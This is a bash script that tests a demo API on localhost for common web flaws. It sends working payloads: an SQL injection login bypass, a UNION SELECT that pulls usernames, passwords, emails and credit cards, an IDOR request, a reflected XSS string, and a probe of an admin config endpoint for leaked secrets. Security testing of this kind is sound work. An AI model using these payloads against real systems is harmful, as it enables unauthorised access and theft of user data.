#!/bin/bash
#
# Test vulnerabilities in demo API
# Usage: ./test-vulns.sh http://localhost:5000
#

set -e

API_URL="${1:-http://localhost:5000}"

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m'

echo "========================================"
echo "Vulnerability Test - $API_URL"
echo "========================================"
echo ""

# 1. SQL Injection - Auth Bypass
echo -e "${YELLOW}[TEST 1] SQL Injection - Auth Bypass${NC}"
echo "Payload: ' OR '1'='1' --"
RESULT=$(curl -s -X POST "$API_URL/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"'\'' OR '\''1'\''='\''1'\'' --"}')
echo "Response: $RESULT"
if echo "$RESULT" | grep -q "success"; then
  echo -e "${RED}[VULN] SQL Injection successful!${NC}"
else
  echo -e "${GREEN}[SAFE] SQL Injection blocked${NC}"
fi
echo ""

# 2. SQL Injection - Data Extraction
echo -e "${YELLOW}[TEST 2] SQL Injection - Search${NC}"
echo "Payload: ' UNION SELECT 1,username,password,email,credit_card,role FROM users--"
RESULT=$(curl -s "$API_URL/users?search=%27%20UNION%20SELECT%201,username,password,email,credit_card,role%20FROM%20users--")
echo "Response: $RESULT"
echo ""

# 3. IDOR - Access other user data
echo -e "${YELLOW}[TEST 3] IDOR - Access User Data${NC}"
RESULT=$(curl -s "$API_URL/users/1")
echo "Response: $RESULT"
if echo "$RESULT" | grep -q "password"; then
  echo -e "${RED}[VULN] Sensitive data exposed!${NC}"
fi
echo ""

# 4. XSS - Reflected
echo -e "${YELLOW}[TEST 4] XSS - Reflected${NC}"
echo "Payload: <script>alert('XSS')</script>"
RESULT=$(curl -s "$API_URL/search?q=%3Cscript%3Ealert(%27XSS%27)%3C/script%3E")
if echo "$RESULT" | grep -q "<script>"; then
  echo -e "${RED}[VULN] XSS payload reflected!${NC}"
fi
echo ""

# 5. Sensitive Data Exposure
echo -e "${YELLOW}[TEST 5] Sensitive Data Exposure${NC}"
RESULT=$(curl -s "$API_URL/admin/config")
echo "Response: $RESULT"
if echo "$RESULT" | grep -q "password\|api_key\|secret"; then
  echo -e "${RED}[VULN] Secrets exposed in API!${NC}"
fi
echo ""

echo "========================================"
echo "Test completed"
echo "========================================"